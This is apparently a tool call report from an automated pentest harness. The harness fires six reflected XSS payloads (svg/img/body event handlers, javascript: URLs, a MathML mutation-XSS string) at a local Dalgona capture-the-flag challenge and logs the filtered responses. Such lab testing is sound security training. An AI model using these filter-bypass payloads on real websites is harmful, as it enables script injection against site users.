# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: bypass_xss_filter_no_space
- **Call ID**: 3ETEhxwYxIFp0TxqmIzoYhiYU9e

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=alert('XSS')%3E
    /page?name=%22%3E%3Cimg/src=x%20onerror=alert('XSS')%3E
    /page?name=%22%3E%3Cbody/onload=alert('XSS')%3E
    /page?name=%22%3E%3Ciframe/src=javascript:alert('XSS')%3E
    /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3C/style%3E%3Cimg/title=%22--%3E%3Cimg/src/onerror=alert('XSS')%3E%3C/mglyph%3E%3C/table%3E%3C/mtext%3E%3C/math%3E
    /page?name=%22%3E%3Ca/href=%22javascript:alert('XSS')%22%3Eclick%3C/a%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/6] /page?name=%22%3E%3Ciframe/src=javascript:alert('XSS')%3E -> Status: 200, Size: 1031 bytes
[info] [2/6] /page?name=%22%3E%3Cimg/src=x%20onerror=alert('XSS')%3E -> Status: 200, Size: 1027 bytes
[info] [6/6] /page?name=%22%3E%3Ca/href=%22javascript:alert('XSS')%22%3Eclick%3C/a%3E -> Status: 200, Size: 1036 bytes
[info] [5/6] /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3C/style%3E%3Cimg/title=%22--%3E%3Cimg/src/onerror=alert('XSS')%3E%3C/mglyph%3E%3C/table%3E%3C/mtext%3E%3C/math%3E -> Status: 200, Size: 1097 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=alert('XSS')%3E -> Status: 200, Size: 1020 bytes
[info] [3/6] /page?name=%22%3E%3Cbody/onload=alert('XSS')%3E -> Status: 200, Size: 1021 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #4: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2758920897.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /page?name=%22%3E%3Ciframe/src=javascript:alert('XSS')%3E
Status: 200
Size: 1031 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:24:44 GMT
Content-Length: 1031


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">frame/src=javascript:alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">frame/src=javascript:alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Cimg/src=x%20onerror=alert('XSS')%3E
Status: 200
Size: 1027 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:24:44 GMT
Content-Length: 1027


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">mg/src=x onerror=alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">mg/src=x onerror=alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Ca/href=%22javascript:alert('XSS')%22%3Eclick%3C/a%3E
Status: 200
Size: 1036 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:24:44 GMT
Content-Length: 1036


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">/href="javascript:alert()">clicka>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">/href="javascript:alert()">clicka>">
  24 |                 </form>
  25 |             </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3C/style%3E%3Cimg/title=%22--%3E%3Cimg/src/onerror=alert('XSS')%3E%3C/mglyph%3E%3C/table%3E%3C/mtext%3E%3C/math%3E
Status: 200
Size: 1097 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:24:44 GMT
Content-Length: 1097


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">ath>text>able>glyph>tyle><!--style>mg/title="-->mg/src/onerror=alert()>mglyph>table>mtext>math>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">ath>text>able>glyph>tyle><!--style>mg/title="-->mg/src/onerror=alert()>mglyph>table>mtext>math>">
  24 |                 </form>
  25 |             </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=alert('XSS')%3E
Status: 200
Size: 1020 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:24:46 GMT
Content-Length: 1020


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Cbody/onload=alert('XSS')%3E
Status: 200
Size: 1021 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:24:46 GMT
Content-Length: 1021


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">ody/onload=alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">ody/onload=alert()>">
  24 |                 </form>
  25 |             </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /page?name=%22%3E%3Ciframe/src=javascript:ale...   200      1031      
[info] 2      /page?name=%22%3E%3Cimg/src=x%20onerror=alert...   200      1027      
[info] 6      /page?name=%22%3E%3Ca/href=%22javascript:aler...   200      1036      
[info] 5      /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctabl...   200      1097      
[info] 1      /page?name=%22%3E%3Csvg/onload=alert('XSS')%3E     200      1020      
[info] 3      /page?name=%22%3E%3Cbody/onload=alert('XSS')%3E    200      1021      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
